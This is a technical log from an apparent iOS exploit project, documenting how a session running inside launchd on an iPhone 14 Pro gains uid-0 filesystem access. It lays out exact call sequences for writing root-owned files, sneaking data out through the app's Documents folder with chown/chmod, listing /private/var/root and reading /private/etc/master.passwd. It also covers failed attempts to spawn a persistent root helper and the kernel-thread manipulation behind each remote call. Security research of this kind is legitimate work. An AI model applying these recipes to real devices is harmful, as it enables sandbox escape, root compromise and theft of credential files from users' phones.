# The uid-0 file channel (rc87 → rc100)

Once the session is running on a **launchd (pid 1)** thread the demo can call
libc in launchd's context. That gives uid-0 filesystem access. This file records
what was proven, the exact recipe, and the edges that were hit on the way.

Device: iPhone 14 Pro (`iPhone15,2`), iOS 27.2 `24B119`. All runs below are
"RC ROOTTEST (RECOVERABLE)" on a clean or same boot; see
[findings-log.md](findings-log.md) for the per-build history.

## 1. Proof of a uid-0 write: `/private/var/root/terminus-root-proof.txt`

rc93 (2026-12-29) — the demo had launchd do, with the kernel R/W to build the
path in launchd memory first:

```
open("/private/var/root/terminus-root-proof.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644) -> 24
write(fd, "terminus uid-0 write ok", 21) -> 21
close(fd)                                 -> 0
access(path, F_OK) -> 0   open(path, O_RDONLY) -> 24   lseek(fd, 0, SEEK_END) -> 21
```

`/private/var/root` is root-owned and the app sandbox cannot see it (the app's
own `read` of the same path is `-1`). The file was 21 bytes. It is still there:
the rc99 directory listing below shows it (inode `52073854`).

## 2. The read-back channel: launchd writes into our `Documents`

Reading data *out* of launchd is the hard half: the demo cannot read launchd's
user address space (its `rc_read_safe` rejects user VAs via `rc_kptr_ok`, and
the ANE read path only reaches kernel memory). rc95 found the bridge:

```
launchd: open(<app container>/Documents/terminus_root_dump.txt, O_CREAT|O_WRONLY, 0644) -> 25
launchd: write(fd, "root\n", 5) -> 5 ; close
app:     [NSData dataWithContentsOfFile:Documents/terminus_root_dump.txt] -> 5 bytes "root\n"
```

So the app's own container is writable from launchd, and the app reads it back
with ordinary sandbox rights. (An earlier probe, rc72, had `access()` returning
`-1` for a path inside the `Documents/LOGS TERMINUS` subfolder; files created
directly in `Documents` work. Do not use subfolders for the bridge.)

**Permissions matter.** Files that launchd creates in the container are owned by
uid 0. Before rc98 the app could not read them and the Files app showed them
greyed out (not selectable, cannot upload). rc98 fixed it in the session:

```
chown(path, 501, 501) -> 0     chmod(path, 0644) -> 0
```

after which the app reads the file as its own and Files can move/upload it.

## 3. Root file read: the proof file and the `/private/var/root` listing

The recipe used by rc96–rc100, in one session, using a `malloc(0x1000)` buffer
in launchd as scratch:

```
fd  = open("/private/var/root/terminus-root-proof.txt", O_RDONLY)   -> 25
n   = read(fd, buf+0x400, 0x400)                                    -> 21
close(fd)
od  = open(<Documents>/rp.txt, O_CREAT|O_WRONLY|O_TRUNC, 0644)      -> 25
write(od, buf+0x400, n)                                             -> 21
close(od); chown(path, 501, 501); chmod(path, 0644)

dd  = open("/private/var/root", O_RDONLY)                            -> 25
dn  = __getdirentries64(dd, buf+0x400, 0x400, buf+0x900)             -> 312
close(dd)
od2 = open(<Documents>/rd.bin, O_CREAT|O_WRONLY|O_TRUNC, 0644)       -> 25
write(od2, buf+0x400, dn)                                            -> 312
close(od2); chown; chmod
```

Then, after the session is restored, the app reads `Documents/rp.txt` and
`Documents/rd.bin`, logs them and (optionally) copies them to
`Documents/LOGS TERMINUS/` for upload.

rc99 results (logs in this repo):

- `rp.txt` = 21 bytes: `terminus uid-0 write`
- `rd.bin` = 312 bytes, parsed (Darwin `dirent64`: ino@0, seekoff@8, reclen@16,
  namlen@18, type@20, name@21) in
  [roottest-rc99-root-dir-parsed.txt](../logs/roottest-rc99-root-dir-parsed.txt):

  | type | inode | name |
  | --- | --- | --- |
  | 4 dir | 35 | `.` |
  | 4 dir | 2 | `..` |
  | 8 | 18333 | `.aks_allowlist` |
  | 8 | 51264 | `.mkb_seshat_health` |
  | 8 | **52073854** | **`terminus-root-proof.txt`** |
  | 8 | 64968 | `.aks_migrate` |
  | 4 dir | 36 | `Library` |
  | 8 | 46 | `.bootstrapped` |

(The app's first dirent parser assumed the wrong layout and printed an empty
name list in rc99; rc100 fixes it and adds a second, differently-owned file,
`/private/etc/master.passwd` → `mpw.txt`, as a read-breadth check.)

## 4. What still does not work

### `exec` of the app's own binary

The goal of a *separate* persistent root helper (spawn our own binary from
launchd's context) did not land. The experiments, in order:

| build | test | result |
| --- | --- | --- |
| rc44 | `posix_spawn` of a system daemon from **watchdogd**'s session | `EPERM` (watchdogd's sandbox) |
| rc60 | `posix_spawn` of three system daemons from **launchd** | `0` each (launchd is unsandboxed) |
| rc61–62 | `posix_spawn(self, ["rcroot"])` from launchd | `0`, no helper log, no ctor marker |
| rc71–72 | posix_spawn file actions → app container (`LOGS TERMINUS` subfolder) | `ENOENT` (use `Documents` directly, see §2) |
| rc87 | `open("/private/var/tmp/terminus_wtest", O_CREAT)` | **fd 24** — launchd can create there |
| rc89 | `access(exePath, X_OK)` → `0`; file actions → `trm_child.log`; `posix_spawn(self)` → `0`; `waitpid(-1, WNOHANG)` → 671; child log **0 bytes** | exec accepted, child silent |
| rc90 | control `posix_spawn("/bin/ls")` | `2` (ENOENT — no `/bin/ls` on 27.2) |
| rc91 | `access()` probe of 14 system paths: only `/bin/ps`, `/sbin/launchd`, `/usr/libexec/logd_helper`, `/usr/libexec/watchdogd` exist. `posix_spawn("/bin/ps")` → `0`; `waitpid` → 715; **child log 189 bytes** | a system binary works end to end |
| rc92 | `posix_spawn(self)` with `DYLD_PRINT_LIBRARIES=1`; wait status via memcmp oracle | **status `0x0006` = SIGABRT**; child log still 0 bytes → dyld aborts before printing |
| rc93 | `posix_spawn("/usr/lib/dyld", exe, "rcroot", log)` | `8` = **ENOEXEC** (`/usr/lib/dyld` exists but is not an executable image) |
| rc94 | launchctl route: `access /bin/launchctl`, `/usr/libexec/launchctl`, `/usr/local/bin/launchctl`, `/Library/LaunchDaemons` | all `-1`; `/System/Library/LaunchDaemons` exists but there is no `launchctl` to bootstrap a plist |

So: system binaries spawn and run; the app-bundle image is refused (SIGABRT,
no output). The launchd-job route is closed for lack of `launchctl`. **Root
file access is done in-session instead**, which is what rc93–rc100 use.

### Readback limits

- The app cannot read launchd memory directly (`rc_kptr_ok` rejects user VAs;
  ANE reads are kernel-only). Only the Documents bridge carries data out.
- In-session values visible to the demo without the bridge are just the
  function return value in `x0` (fds, sizes, errno, pids) — and boolean oracles
  by `memcmp` against a blitted guess (used in rc92 to read the wait status).

## 5. Session bookkeeping around the file ops

- Everything runs in one session: rc99 made ~30 remote calls (malloc, 13 blit
  chunks for the 0x400-byte image, open/read/close/write/chown/chmod ×2,
  getdirentries64, and the guard/reply churn between them) and restored cleanly.
  Sessions of 30–50 calls are routine once the guard is delivered.
- Remote calls are synchronous: each one is a reply → fault → exception
  message cycle (~200 ms+ each when the ANE/KBULK path is used for reads).
- The `tss:` line in the log is `rc_target_clear_in_mach_exception()`: it
  clears `TH_IN_MACH_EXCEPTION` (bit 15 at `thread+0xc8`) before each reply by
  zero-then-kmax on the options qword (`want=0x2` after the first call).
